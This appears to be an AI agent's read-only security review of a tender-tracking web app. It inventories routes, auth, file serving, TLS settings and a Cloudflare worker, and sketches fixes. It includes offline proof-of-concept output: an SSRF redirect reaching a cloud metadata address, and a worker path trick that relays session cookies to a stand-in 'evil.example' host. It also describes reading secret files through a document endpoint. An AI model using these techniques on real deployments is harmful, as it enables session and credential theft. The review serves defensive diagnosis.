# Tender Radar - security area notes (read-only inspection, 2026-11-28)

Scope: tender_dashboard/app.py, api/index.py, vercel.json, .vercelignore, cloudflare/{worker.js,build.mjs,wrangler.jsonc},
root server.py, crontrig.py, pushp.py, pxcap.py, pxmsme.py, localrefresh.py, sw.js, plus a verify=False sweep of all *.py.
No secret values appear here. Line numbers are CURRENT (files as of session start; same hashes as baseline_src).

Scratch artefacts (all under scratchpad/agents/security/):
- routes_ast.py        AST route inventory of app.py (no import)
- docs_hosts.py        classifies every stored docs URL against the new /api/doc allowlist (DB opened mode=ro)
- redirect_test.py     offline replay of app.py redirect check (sockets + DNS stubbed)
- relpath_test.py      offline replay of app.py:540-547 relative-path containment (Windows + Linux)
- worker_test/         offline Node harness for cloudflare/worker.js (global fetch stubbed)
- lean_oct2/           Oct-2 app.py etc. extracted from tender-radar-lean.zip (has no /api/doc or /api/push_tenders yet)

IMPORTANT deployment context
- Production (Vercel + Cloudflare) most likely still runs the pre-edit code: cloudflare/dist was built 2026-11-26 10:32 and
  deploy_live.ps1 was last touched 2026-11-26 10:30; today's edits (17:50-17:57) have not been deployed by anything visible.
  => production /api/doc is probably still the audit's version (no URL validation, verify=False, find_static relative branch).
- BUT the local app (RUN_TENDER_RADAR.cmd -> python app.py) picks up today's edits on its next start, and the local full
  refresh is the run that feeds static portals + mirrors to production (tenders.py:1548-1574).

---------------------------------------------------------------------------------------------------------------------
## a) Route inventory (app.py)

Auth legend: none / session (require_token, only enforced when AUTH_ON) / CRON (Authorization: Bearer CRON_SECRET) /
PUSHKEY (X-Push-Key == env TENDER_PUSH_KEY). "Blob" = cloud_sync middleware (app.py:136-152) runs for every /api/* path:
ensure_fresh before the handler (max_age 0 for POST/DELETE and /api/cron, 30 s otherwise) and upload after a <400 POST/DELETE
(except /api/login, /api/logout) or /api/cron. The ensure_fresh call happens BEFORE any auth check.

| line | method | path | auth | side effects |
|---|---|---|---|---|
| 99  | GET    | /api/me | none | returns auth_required, signed_in, user (user only when signed in) |
| 105 | POST   | /api/login | none (10 fails/15 min per first X-Forwarded-For hop, in-memory) | sets tr_session cookie |
| 125 | POST   | /api/logout | none | deletes cookie client-side only (no server revocation) |
| 156 | GET    | /api/push/key | session | VAPID public key |
| 163 | POST   | /api/push/subscribe | session | INSERT push_sub (endpoint must start https://, has p256dh); Blob upload |
| 178 | POST   | /api/push/test | session OR CRON (open if AUTH_ON false) | web push to all/one device type, INSERT notify_log, Blob upload |
| 201 | POST   | /api/push/unsubscribe | session | DELETE push_sub |
| 345 | GET    | / | none | dashboard.html |
| 351 | GET    | /manifest.json | none | static |
| 357 | GET    | /sw.js | none | static |
| 364 | GET    | /icons/{filename} | none | basename() -> icons/<name>, png or svg+xml media type |
| 374 | GET    | /favicon.ico | none | static |
| 379/380 | GET | /nic_2025_banner.png, /icons/nic_2025_banner.png | none | static |
| 390/391 | GET | /NIC_2025_Final.pdf, /api/nic-pdf | none | static 5 MB PDF |
| 401 | GET    | /api/cron | CRON on serverless (503 if unset); NONE locally when CRON_SECRET unset | full refresh notify=True (scrape, notify, DB writes), Blob sync |
| 422 | GET    | /api/health | none | AUTH_ON: status + last_refresh_at; AUTH_ON false: count + full last_refresh (sources/errors) |
| 433 | GET    | /api/data | session | everything: opps incl. notes, schedules, notify_log(30), push device endpoints, channels |
| 468 | GET    | /api/progress | session | progress dict |
| 473 | POST   | /api/auth_check | session | none |
| 478 | POST   | /api/refresh | session | refresh notify=False (serverless waits), Blob upload |
| 483 | POST   | /api/review | session | UPDATE reviewed_at |
| 492 | POST   | /api/review_all | session | UPDATE reviewed_at for all |
| 501 | POST   | /api/star | session | UPDATE starred |
| 509 | POST   | /api/notes | session | UPDATE notes |
| 517 | GET    | /api/doc | session, except ANY id starting "nic" (NIC PDF, unauthenticated) | outbound fetch or local file read |
| 593 | POST   | /api/push_tenders | PUSHKEY (plain != compare) | upsert up to 500 items (FIELDS only), Blob upload |
| 619 | POST   | /api/portal_check | session | INSERT portal_check |
| 627 | POST   | /api/opp | session | upsert any id (incl. docs/link), sets manual=1 |
| 646 | GET    | /api/schedules | session | read |
| 652 | POST   | /api/schedule | session | INSERT schedule (croniter) |
| 669 | DELETE | /api/schedule/{sid} | session | DELETE |
| 677 | POST   | /api/schedule/{sid}/toggle | session | UPDATE |
| 689 | GET    | /api/notify_log | session | read |
| 694 | GET    | /api/notify/preview | session | NEW today; read-only, parameterised IN (?...) lists (tenders.py:1602-1690) |
| 707 | POST   | /api/test_notify | session | desktop/Telegram/push send, notify_log |
| 724 | GET    | /api/stats | session | read |
| 762 | GET    | /api/export.csv | session | CSV of all rows incl. notes (no formula escaping) |
| 773 | GET    | /api/export.xlsx | session | XLSX (openpyxl turns "=..." strings into formulas); hyperlink styling lands on column 22 "RFP URL", not "Official link" (minor bug) |
| auto | GET | /docs, /redoc, /openapi.json, /docs/oauth2-redirect | none | FastAPI defaults (app.py:36 sets no docs_url=None); full API schema public on Vercel and via the worker |

41 decorated registrations + 4 FastAPI auto routes. Unauthenticated: /api/me, /api/login, /api/logout, all static routes,
/api/health, /api/doc for id "nic*", docs routes. What they leak: route/parameter schema (/openapi.json), alive+last refresh
time (/api/health), the public NIC PDF. With AUTH_ON false (local default, or Vercel if TENDER_LOGIN_* env vars are ever
missing - app.py:43/90 fail open) every route is open.

Session-renewal detail: require_token sets the renewed cookie on the injected Response; endpoints that return their own
Response (export.csv/xlsx, /api/doc) silently drop it (FastAPI only merges sub-response headers for non-Response returns).
Harmless, but means those endpoints never send Set-Cookie (relevant to edge caching, see e).

CSRF: SameSite=Lax cookie (app.py:83-84) + FastAPI 0.142.2 strict_content_type=True default (JSON bodies only parsed for
application/json) block cross-site writes on Vercel. Locally (AUTH_ON false) body-less POSTs (/api/refresh, /api/review_all,
/api/test_notify, /api/schedule/{id}/toggle) and GET /api/cron can be fired cross-site (simple requests), subject to Chrome's
local-network-access prompt. No Host-header validation locally -> DNS rebinding can read /api/data and chain into the
relative /api/doc branch (below) to read .env.secrets / config.toml.

---------------------------------------------------------------------------------------------------------------------
## b) /api/doc end to end (app.py:517-589, current local version)

1. which in {bid,rfp} (524-526). id is the only other input; URL comes from opp.docs JSON (533-536). User-controlled
   indirectly: docs is writable by /api/opp (session; save_opp passes every key to T.upsert, FIELDS includes docs,
   tenders.py:288-289) and /api/push_tenders (PUSHKEY), and by scrapers (portal HTML).
2. id == "nic:2025" or id.startswith("nic") -> NIC PDF, no auth (527-530). Only nic:2025 exists in the DB.
3. require_token (531).
4. Relative branch (540-547): candidate = normpath(join(T.HERE, url.lstrip("/"))); must start with abspath(HERE)+sep.
   T.HERE is absolute (tenders.py:22). Replay (relpath_test.py):

| docs value | Windows inside HERE / file exists | Linux (/var/task) |
|---|---|---|
| NIC_2025_Final.pdf, /NIC_2025_Final.pdf | served | served |
| config.toml (contains [push].push_key) | SERVED | SERVED (config.toml is deployed) |
| seed.db | SERVED | SERVED (deployed; public data only, make_seed.py strips notes/push_sub) |
| .env.secrets (CRON_SECRET) | SERVED locally | not deployed (.vercelignore .env*) |
| tenders.db, app.py | SERVED locally | app.py served (source) |
| ../server.py, ..\\server.py, C:\\Windows\\win.ini, UNC \\\\host\\share | blocked (403) | literal names inside /var/task -> 404 |
| /etc/passwd, //host/share, file:///etc/passwd | inside-HERE path that does not exist -> 404 | 404 |

   => the audit's ../ traversal (old find_static branch) is fixed; any file INSIDE the app dir is still servable
   (media_type application/pdf, attachment). The exists() check runs after containment, so no UNC/SMB probe on Windows.
   DB: the only relative docs values are nic:2025 -> /NIC_2025_Final.pdf, already handled by step 2, so restricting this
   branch to an explicit list {"NIC_2025_Final.pdf"} changes no current behaviour.
5. Absolute branch: validate_doc_url (329-343): scheme must be https; hostname must be in ALLOWED_DOC_HOSTS (290-299:
   eprocure.gov.in, bidplus.gem.gov.in, gem.gov.in, search/projects.worldbank.org, procurement-notices.undp.org,
   www.adb.org, www.undp.org); is_blocked_host resolves the name and rejects private/loopback/link-local (312-328; fails
   closed on DNS error). DNS is re-resolved by requests afterwards (TOCTOU; only matters for attacker-controlled DNS).
6. requests.get(url, timeout=60, verify=True, stream=True, allow_redirects=True) (553-555). Redirects are followed
   automatically, THEN "for resp in r.history: validate_doc_url(resp.url)" (557-561). r.history holds the responses of the
   URLs that redirected, never the final r.url. redirect_test.py (HTTP + DNS stubbed):

```
requests sent to: ['https://bidplus.gem.gov.in/showbidDocument/123', 'http://169.254.169.254/latest/meta-data/iam/']
r.history urls (what app.py validates): ['https://bidplus.gem.gov.in/showbidDocument/123']
history check passes: True
final r.url (never validated): http://169.254.169.254/latest/meta-data/iam/ -> (False, 'only https URLs are allowed')
body returned to user: b'INTERNAL-METADATA'
```
   => one open redirect on any allowlisted host re-opens SSRF (on Lambda the interesting local target is the runtime API
   on 127.0.0.1:9001; locally the solver on 127.0.0.1:8000 and the app itself).
7. Size: Content-Length > 50 MB -> 413; then chunks accumulated in memory to 50 MB (563-580). Whole body buffered, then a
   plain Response (588). Vercel caps a buffered function response at about 4.5 MB, so larger documents cannot be served
   from Vercel in any case; StreamingResponse avoids the buffer. No status-code check: a portal 404/500/login HTML page is
   returned as "<ref>_bid.pdf" with the upstream Content-Type (attachment, so not rendered inline).
8. Filename: reference sanitised to [A-Za-z0-9._-]{<=70}; ext from URL path (585-587) - fine.
9. Error text includes str(exception) (584) - may echo internal URL; minor.

Impact of the new allowlist on stored data (docs_hosts.py, DB copy, mode=ro):

| source | open-row doc URLs | verdict |
|---|---|---|
| GeM (bidplus.gem.gov.in) | 26 | allowed |
| ADB (www.adb.org) | 2 | allowed |
| BHEL 120, Invest India 110, KVIC 63, NABARD 62, NTPC 47, EXIM 38, QCI 31, GIZ 31, UNIDO 30, Oil India 27, SIDBI 25, NSIC 25, NIRDPR 25, ONGC 25, BIS 25, MPEDA 24, ECGC 22, APEDA 17, HPCL 17, Cochin 16, DFCCIL 12, DEA 10, NID 10 (4 are http://), DC-MSME 10, DPIIT 8, ITC 8, PLEXCONCIL 7, IIFT 6, NPC 4, Pharmexcil 4, Tea Board 3, SRTEPC 2, AIIB 1, DGFT 1 | 866 | BLOCKED (403 "host not in allowlist" / "only https") |

Open rows with docs: 876. With at least one allowed URL: 25. nic:2025: 1 (NIC branch). Rows that lose every document
button: 850 (97%). The dashboard always routes docs through /api/doc (dashboard.html:1437, 1632-1633, 1849-1851), so users
get a failed download with no explanation.

Other file-serving routes: /icons/{filename} uses basename (366) - no traversal on Windows or Linux; fixed-name routes
(/, manifest, sw.js, favicon, banner, NIC PDF) use find_static (276-281: HERE then os.getcwd(), fixed names only). No
catch-all route. GET /config.toml, /seed.db, /tenders.db, /.env.secrets -> 404 from FastAPI (no route). On Vercel the
FastAPI zero-config preset serves only public/** from the CDN and there is no public/ folder, so root files are bundled
into the function but not CDN-served - UNVERIFIED live (ask the user to run `curl -I https://tender-radar-tau.vercel.app/config.toml`
and `/seed.db`, expect 404). The only route that can return config.toml/seed.db/app source is the /api/doc relative branch.

---------------------------------------------------------------------------------------------------------------------
## c) Sessions / auth (app.py:38-128)

- Key: sha256(f"{TENDER_SESSION_SECRET}|{TENDER_LOGIN_USER}|{TENDER_LOGIN_PASSWORD}") (51). Env only; not random per
  process, so sessions survive cold starts. If TENDER_SESSION_SECRET is unset the key is derived only from user+password:
  a stolen cookie (payload user|exp + HMAC) allows offline password guessing; README says Vercel holds the secret.
- Cookie: tr_session, HttpOnly, SameSite=Lax, Path=/, host-only, Secure iff X-Forwarded-Proto == https (78-84; header is
  client-controlled locally, set by Vercel/worker in production). Max-Age 400 days (41). Docstring (11) still says 30 days.
- Renewal: any require_token request with exp < now + 399 d re-issues a fresh 400-day cookie (95-96) => effectively
  permanent while used once per 400 days. No server-side revocation list; logout (125-128) only clears the browser copy.
  Revocation = change TENDER_LOGIN_PASSWORD or TENDER_SESSION_SECRET + redeploy. The token is not bound to a host: a
  cookie from pages.dev works on vercel.app and vice versa.
- Login limiter (46, 109-120): dict in process memory -> per serverless instance, reset on every cold start, parallel
  instances each allow 10. Key = first X-Forwarded-For hop; Vercel overwrites XFF, so via the Cloudflare worker every
  user is keyed on a Cloudflare egress IP (shared lockouts possible; limiting weak). Locally XFF is spoofable. The dict is
  never pruned. compare_digest for user and password (114-115). 0.6 s sleep on failure.
- AUTH_ON false when either env var missing (43) -> require_token returns immediately (90-91): fail-open. Startup warning
  only when run via __main__ off 127.0.0.1 (810-811); Vercel never executes that block.

## d) Secret-checked endpoints

- /api/cron (401-419): env CRON_SECRET; compare_digest on str (TypeError -> 500 on non-ASCII header; harmless). Static
  bearer, replayable by design; no cool-down, so a holder can re-run 300 s refreshes with notify=True at will (phone/
  desktop spam, function cost). Locally CRON_SECRET is not in the environment (it lives in .env.secrets, read only by
  crontrig.py) -> local /api/cron is an unauthenticated GET.
- /api/push/test (178-198): session OR Bearer CRON_SECRET (compare_digest on bytes).
- /api/refresh (478-480): session; per-instance threading.Lock (45, 221-229) only.
- /api/push_tenders (593-616): env TENDER_PUSH_KEY; `request.headers.get("x-push-key") != key` (601) - not constant-time.
  Validation: items[:500]; keys filtered to T.FIELDS + id; values str()[:4000]; T.upsert recomputes relevance/themes/flags,
  blanks non-http(s) links (tenders.py:352-353), blanks empty docs, skips manual rows (372-374). NOT validated: id (any
  existing non-manual row can be overwritten: status, deadline, docs, link, title), status vocabulary, docs content
  (any URL or relative path -> feeds /api/doc), http(s) phishing links. HTML injection: dashboard escapes every rendered
  field with esc() (dashboard.html:1316) and only relevance (server-computed int) is interpolated raw - no XSS found.
  CSV/XLSX export does not neutralise leading = + - @ (openpyxl stores "=..." as a live formula).
- Clients of the push key read config.toml [push].push_key: tenders.py:1419/1433 (mirror_all), 1550/1559 (refresh
  push), fetch_stategep.py:352-356, pushp.py:11-12. config.toml:114 documents that it must equal TENDER_PUSH_KEY.

## e) Cloudflare worker (cloudflare/worker.js == cloudflare/dist/_worker.js, deployed 2026-11-26)

- Static from ASSETS: '/', '/sw.js', '/manifest.json', '/nic_2025_banner.png', '/NIC_2025_Final.pdf', /icons/*.png and
  /api/nic-pdf (6-7, 54-64). Everything else -> forward() (25-48): copies ALL request headers (Cookie, Authorization,
  X-Push-Key, cf-*), deletes host, sets X-Forwarded-Host/Proto, redirect manual, rewrites same-origin Location.
- Target = new URL(url.pathname + url.search, APP_ORIGIN) (26). WHATWG resolution treats a pathname starting with "//"
  as a scheme-relative reference. Offline harness (worker_test/harness.mjs, fetch stubbed):

```
"//evil.example/steal?x=1"  -> fetched https://evil.example/steal?x=1 | cookie forwarded: tr_session=FAKE-COOKIE | auth forwarded: Bearer FAKE | status 200
"//evil.example"            -> fetched https://evil.example/           | cookie forwarded: tr_session=FAKE-COOKIE | auth forwarded: Bearer FAKE | status 200
"/api/data"                 -> fetched https://tender-radar-tau.vercel.app/api/data (expected)
```
  A browser sends https://tender-radar-3lq.pages.dev//evil.example/x (or /\evil.example/x, which browsers normalise to
  //) with the pages.dev tr_session cookie; the worker relays it, plus the response body, from the dashboard origin.
  Whether Cloudflare's edge merges the double slash before invoking a Pages _worker.js is not verifiable offline.
- No caching code; responses pass through unchanged. API responses carry no Cache-Control; export URLs end in .csv/.xlsx
  (extensions Cloudflare caches by default on zones). Whether pages.dev subrequests use the edge cache is unverified ->
  add Cache-Control: private, no-store for /api/* as defence in depth.
- No security headers anywhere (no CSP/frame-ancestors/HSTS/nosniff in app.py, worker.js, vercel.json). SameSite=Lax
  keeps cookies out of cross-site iframes, so clickjacking is largely neutralised.
- sw.js:41-55 caches 200 responses of /api/data in Cache Storage (offline use); logout clears all caches
  (dashboard.html:1360-1361). Residual: cached data stays on a device that never logs out. Other /api/* never cached (58).

## f) Root server.py (CAPTCHA solver API)

- Bind: no __main__; docstring (4) and Dockerfile CMD (Dockerfile:13) use --host 0.0.0.0; root README:186 and
  cppp_dashboard.py:505 use 127.0.0.1. Nothing in the project starts it automatically.
- API_KEY env, default "" (45) -> no auth; guard (128-137) compares with != . /health (173) and /recent (178, thumbnails +
  answers of the last 12 solves) are never guarded, even with API_KEY set. /metrics guarded.
- Clients never send X-API-Key: tenders.py:932 (/solve), 1030 (/feedback), fetch_stategep.py:32 (/health), 38 (/solve).
  Turning API_KEY on today would 401 every CPPP/GeP solve, and those failures are swallowed.
- CORS (85-86): TODAY's change -> default origins http://localhost:8090,http://127.0.0.1:8090 (methods GET/POST, any
  header). The docstring (24) still says default "*". No browser code calls the solver (dashboard.html has no :8000), so no
  functional impact. CORS only stops browsers reading responses; multipart POSTs to /solve and /feedback are "simple"
  requests and still reach the server cross-site.
- Rate limit: 120/min per request.client.host, in memory, unbounded dict (46, 131-137). infer_lock serialises inference.
- /feedback (204-215): text normalised to lower and fullmatched against [0-9a-z]{1,12} (config.py:4) -> filename
  "<text>_<ms>.png" in feedback/, no traversal; image re-encoded by Pillow (no raw bytes written). Disk use per call is
  bounded by the re-encoded PNG; read_image catches only UnidentifiedImageError/OSError, so a decompression bomb raises
  DecompressionBombError -> 500, and images just under Pillow's limit (~89 MP warning, 178 MP error) cost hundreds of MB
  of RAM. Batch: 64 files x 5 MB each, read fully into memory (141).

---------------------------------------------------------------------------------------------------------------------
## g) Credential consumer map (names only)

| secret | read at | from |
|---|---|---|
| CRON_SECRET | app.py:182 (push_test), app.py:404 (cron) | env (Vercel) |
|  | crontrig.py:2-3 | file tender_dashboard/.env.secrets (line CRON_SECRET=...) |
|  | Vercel Cron | sends it automatically (vercel.json crons) |
| push key | app.py:600 | env TENDER_PUSH_KEY (server) |
|  | tenders.py:1419,1433,1550,1559; fetch_stategep.py:352,356; pushp.py:12 | config.toml [push].push_key (line 117; file IS deployed) |
| TENDER_LOGIN_USER / TENDER_LOGIN_PASSWORD | app.py:38-39 (used 43, 51, 56, 68, 102, 114-115, 122) | env only |
| TENDER_SESSION_SECRET | app.py:40 -> _sign 51 | env only, default "" |
| VAPID_PRIVATE_KEY / VAPID_PUBLIC_KEY / VAPID_SUBJECT | tenders.py:1106-1108 -> send_push 1123-1124; app.py:158,186,463 | env only (public key served at /api/push/key, session) |
| Telegram token / chat id | tenders.py:1101-1102 -> notify 1158-1161; app.py:450 | env TENDER_TELEGRAM_TOKEN/_CHAT_ID first, then config.toml [notify] 45-46 (both empty) |
|  | root gem_watch.py:38-39 | gem_watch.toml:34-35 (empty) |
| BLOB_READ_WRITE_TOKEN | cloudsync.py:21 (store id 22) -> 34, 52, 71-72 | env only (VERCEL_BLOB_API_URL optional, 18) |
| solver API_KEY | server.py:45 -> 129 | env only; no client sends it |
| VERCEL_OIDC_TOKEN | no code consumer (grep) | tender_dashboard/.env.local (vercel env pull, 2026-10-02; expired 2026-10-03 per lead); excluded from deploy (.vercelignore:6,12) |
| Vercel deploy token | deploy_live.ps1:33-37 (passed as CLI --token) | optional file .vercel_deploy_token in root or tender_dashboard (absent now; NOT covered by .vercelignore) |
| GeM login session | gem_login.py:20 writes, fetch_gem_docs.py:53 reads, tenders.py:1471 checks | tender_dashboard/gem_session.json (absent now; NOT covered by .vercelignore) |
| Kaggle | gepwait.py:2-11 via kaggle.exe | user profile, outside project |
| third-party public CMS key | fetch_static.py:1969 (DPIIT "apikey" header) | hard-coded (not a project secret) |
| Cloudflare | wrangler OAuth in user profile; project .wrangler/cache/*.json hold account id/name only | n/a |

Is config.toml / seed.db downloadable from production? No direct route (FastAPI 404; no public/ dir). Only via the
/api/doc relative branch: needs a signed-in session plus a docs value naming the file (writable by the same session via
/api/opp). Production probably still runs the pre-edit find_static branch, which additionally allows ../ traversal and
falls back to os.getcwd() (audit 13.6).

Env-first migration that keeps every current fallback (nothing rotated, nothing breaks):

```python
# tenders.py (new helper)
def secret(env, cfg=None, path=(), file=None):
    """env var first, then config value at path, then KEY=VALUE file. Never logs the value."""
    v = os.environ.get(env, "").strip()
    if v:
        return v
    node = cfg or {}
    for k in path:
        node = node.get(k, {}) if isinstance(node, dict) else {}
    if isinstance(node, str) and node.strip():
        return node.strip()
    if file and os.path.exists(file):
        with open(file, encoding="utf-8") as f:
            for line in f:
                if line.startswith(env + "="):
                    return line.split("=", 1)[1].strip()
    return ""

def push_key(cfg):
    return secret("TENDER_PUSH_KEY", cfg, ("push", "push_key"))

def load_config():          # optional overlay, ignored by deploy + git
    cfg = _load(CONFIG)
    local = os.path.join(HERE, "config.local.toml")
    if os.path.exists(local):
        cfg = _deep_merge(cfg, _load(local))
    return cfg
```
- Replace `push_cfg["push_key"]` / `cfg["push"]["push_key"]` with `T.push_key(cfg)` at tenders.py:1419,1433,1550,1559,
  fetch_stategep.py:352,356, pushp.py:12. Server keeps env TENDER_PUSH_KEY (app.py:600) and switches to
  hmac.compare_digest.
- crontrig.py: `secret = os.environ.get("CRON_SECRET") or <current .env.secrets parse>`.
- Solver: clients send `X-API-Key: T.secret("CAPTCHA_API_KEY", cfg, ("cppp", "api_key"))` when non-empty (tenders.py:932,
  1030; fetch_stategep.py:32,38) BEFORE anyone sets API_KEY on server.py.
- .vercelignore + .gitignore add: config.local.toml, gem_session.json, .vercel_deploy_token, *.token.
- Later (user's choice, no rotation): `setx TENDER_PUSH_KEY ...` locally or move push_key into config.local.toml; then
  delete it from config.toml so the deployed bundle no longer carries it.

---------------------------------------------------------------------------------------------------------------------
## h) TLS verification inventory

Today's edits replaced verify=False by verify=True (the audit lists the old values; urllib3.disable_warnings at
fetch_static.py:24 and tenders.py:907 only make sense with verify=False). Per-site exceptions are swallowed, so a host
that fails certifi verification silently returns nothing and the step is still recorded SUCCESS_*.

| file:line | now | client | hosts | failure handling |
|---|---|---|---|---|
| fetch_static.py:2049-2050 | verify=True (was False) | shared requests.Session for 38 of 43 static fetchers | qcin.org, www.investindia.gov.in, tenders.bhel.com, ntpctender.ntpc.co.in, www.bharatpetroleum.in, www.dgft.gov.in, dea.gov.in, www.nabard.org, mpeda.gov.in, nid.edu, www.eximbankindia.in, main.ecgc.in, www.nsic.co.in, www.oil-india.com, teaboard.gov.in, apeda.gov.in, gjepc.org, nirdpr.org.in, www.giz.de, www.kvic.gov.in, plexconcil.org, apps.powergrid.in, dfccil.com, www.recindia.nic.in, www.bis.gov.in, www.npcindia.gov.in, cochinshipyard.in, pharmexcil.com, www.hindustanpetroleum.com, www.srtepc.in, www.aiib.org, www.dcmsme.gov.in, tenders.ongc.co.in, sailtenders.co.in, www.eepcindia.org, www.niti.gov.in, coffeeboard.gov.in, niftem.ac.in + every doc host they HEAD-check | fetch_static.py:2062-2065 `except Exception: continue`; doc HEAD checks drop rows (e.g. 1441-1446) |
| fetch_static.py:1972 | verify=True | curl_cffi chrome124 | master-dpiit.digifootprint.gov.in | `except Exception: return out` |
| fetch_static.py:2072 | verify=False | __main__ debug runner only | all static hosts | n/a |
| fetch_static.py:358, 654, 1862, 1913 | ignore_https_errors=True | Playwright | www.sidbi.in, www.iift.ac.in, www.unido.org, www.intracen.org | unchanged |
| fetch_static.py:24 | urllib3.disable_warnings at import | process-wide | - | hides every unverified request in the refresh process |
| fetch_stategep.py:271 | verify=True (was False) | curl_cffi chrome124 (serverless GeP) | 31 NIC GeP portals (config.toml stategep.portals: *.gov.in, *.nic.in, eprocurebel.co.in) | fetch_stategep.py:322-324 swallow |
| fetch_stategep.py:160 | ignore_https_errors=True | Playwright (local GeP) | same 31 portals | 345-349 swallow |
| tenders.py:982 | verify=True (was False) | requests | eprocure.gov.in | per-attempt excepts |
| tenders.py:1311 | verify=True (was False) | requests (enrich_from_docs) | every docs host above | per-row except |
| tenders.py:1387 | verify=True (was False) | requests (enrich_money) | every notice link host | per-row except |
| tenders.py:567 | verify=True | curl_cffi safari (ADB) | www.adb.org | falls back to RSS |
| app.py:555 | verify=True (new) | requests (/api/doc) | allowlisted hosts | 502 to user |
| root pushp.py:8 | verify=False | requests (static fetchers + push via urllib, verified) | static hosts | - |
| root pxcap.py:10 | verify=False | requests | sailtenders.co.in, tenders.ongc.co.in | probe script |
| root pz7.py:12 | verify=False | requests | eprocure.andaman.gov.in, etenders.chd.nic.in, ddtenders.gov.in, tenders.ladakh.gov.in, lakshadweep.gov.in, pudutenders.gov.in | probe |
| root pz82.py:11 | verify=False | requests | tender.apeprocurement.gov.in, tender.telangana.gov.in, eproc.cgstate.gov.in | probe |
| root collect_sail.py:18 | verify=False | requests | sailtenders.co.in | data collection |
| root pxmsme.py:9 | ignore_https_errors=True | Playwright | msme.gov.in | probe |

Already proven to verify with certifi (default verification, succeeded in the 2026-11-26 refresh): bidplus.gem.gov.in
(fetch_gem, tenders.py:678; 296 items), search.worldbank.org (fetch_worldbank, 271), procurement-notices.undp.org (12).
Clearly must stay verified, no exception: World Bank, ADB, UNDP, UNIDO, AIIB, GIZ, ITC/intracen, UNGM, QCI's S3 bucket,
Vercel app (live_url), Vercel Blob (vercel.com/api/blob, *.private.blob.vercel-storage.com), api.telegram.org, web-push
services (pywebpush), GeM. Plausible exception candidates (Indian government / PSU hosts, historically prone to missing
intermediates or Indian-CA roots absent from certifi): eprocure.gov.in, the NIC GeP portals, and the .gov.in/.nic.in/
.co.in/.ac.in static hosts above. Only a probe can tell; none is proven broken.

Per-host design (no global disable):
```python
# tender_dashboard/tls.py
import os, urllib.parse, requests
def _host(url): return (urllib.parse.urlsplit(url).hostname or "").lower()
def insecure_hosts(cfg):            # config.toml [tls] insecure_hosts = [] ; default empty
    return {h.lower().lstrip(".") for h in cfg.get("tls", {}).get("insecure_hosts", [])}
def verify_for(url, cfg):
    h, bad = _host(url), insecure_hosts(cfg)
    if h in bad or any(h.endswith("." + b) for b in bad):
        return False
    extra = os.path.join(os.path.dirname(__file__), "certs", "extra-ca.pem")   # certifi + missing intermediates
    return extra if os.path.exists(extra) else True
class PerHostSession(requests.Session):
    def __init__(self, cfg): super().__init__(); self._cfg = cfg
    def request(self, method, url, *a, **kw):
        kw.setdefault("verify", verify_for(url, self._cfg))
        return super().request(method, url, *a, **kw)
```
- fetch_static_all: `session = tls.PerHostSession(cfg)`; record per-portal exceptions (name, type, message) and return them
  so refresh() can store "Static: <portal>" rows in source_health (turns silent drops into INTEGRATION_ERROR).
- curl_cffi sites pass verify=verify_for(url, cfg); Playwright uses ignore_https_errors=(host in insecure set).
- Remove module-level urllib3.disable_warnings (fetch_static.py:24); warn once per exempted host instead.
- Probe (to be run by the user, network allowed, GET of each fetcher's listing URL with verify=True; list SSLError hosts)
  seeds [tls] insecure_hosts or certs/extra-ca.pem.
- Tests: (1) stub adapter asserts verify False only for listed hosts and True/bundle for worldbank/adb/undp/vercel/blob/
  telegram; (2) AST lint test fails on any literal verify=False / ignore_https_errors=True outside tls.py; (3)
  fetch_static_all reports an injected SSLError for one portal instead of swallowing it.

---------------------------------------------------------------------------------------------------------------------
## Fix sketches

SEC-1 worker (cloudflare/worker.js:25-26):
```js
const origin = new URL(env.APP_ORIGIN || DEFAULT_APP_ORIGIN);
if (url.pathname.startsWith('//') || url.pathname.includes('\\')) return new Response('Bad request', { status: 400 });
const target = new URL(origin.href); target.pathname = url.pathname; target.search = url.search;
if (target.origin !== origin.origin) return new Response('Bad request', { status: 400 });
```
(then rebuild dist with build.mjs). Optional: forward only /api/*, /docs-less; strip cf-*/x-forwarded-for before fetch.

SEC-2/SEC-4 /api/doc (app.py:290-343, 549-589): replace the host allowlist with a public-address policy and validate
every hop before it is requested:
```python
def _public(host):
    infos = socket.getaddrinfo(host, None, type=socket.SOCK_STREAM)
    return infos and all(ipaddress.ip_address(i[4][0]).is_global for i in infos)
def validate_doc_url(url):
    p = urllib.parse.urlsplit(url)
    if p.scheme not in ("http", "https") or not p.hostname or p.username or p.password: return False, "bad url"
    if p.port not in (None, 80, 443): return False, "port"
    try: ok = _public(p.hostname)
    except OSError: return False, "dns"
    return (True, "") if ok else (False, "non-public address")
# fetch: allow_redirects=False, loop <=5 hops, urljoin(Location), validate each hop BEFORE requesting it,
# verify=tls.verify_for(hop_url, CFG), check status < 400, StreamingResponse with a running 50 MB cap.
```
Keeps http://nid.edu and every portal working; blocks loopback/private/link-local/metadata at every hop.

SEC-5 relative branch: serve only `{"NIC_2025_Final.pdf"}` (or files under a dedicated docs/ folder with .pdf suffix).

SEC-6 middleware (app.py:136-152): run ensure_fresh/upload only when the request is authenticated
(valid_session(cookie) or path == "/api/cron" with a matching bearer or "/api/push_tenders" with a matching key, or
not AUTH_ON); unauthenticated requests use the instance's current copy.

SEC-12 local hardening: `app.add_middleware(TrustedHostMiddleware, allowed_hosts=["127.0.0.1", "localhost",
"tender-radar-tau.vercel.app", "*.vercel.app"] + extra from TENDER_ALLOWED_HOSTS)`; when not SERVERLESS and CRON_SECRET
unset, reject /api/cron and body-less POSTs whose Sec-Fetch-Site is "cross-site".

Verification commands used (all offline):
- `python -B -I scratchpad/agents/security/redirect_test.py <app.py>`
- `python -B -I scratchpad/agents/security/relpath_test.py`
- `python -B scratchpad/agents/security/docs_hosts.py <scratch db>`
- `node scratchpad/agents/security/worker_test/harness.mjs`
Safe live checks for the user (not run here): `curl -I https://tender-radar-tau.vercel.app/config.toml` (expect 404);
`curl -s -o /dev/null -w "%{http_code} %{size_download}\n" "https://tender-radar-3lq.pages.dev//example.com/"`
(a 200 with example.com's size means SEC-1 is live; expect 400 after the fix).
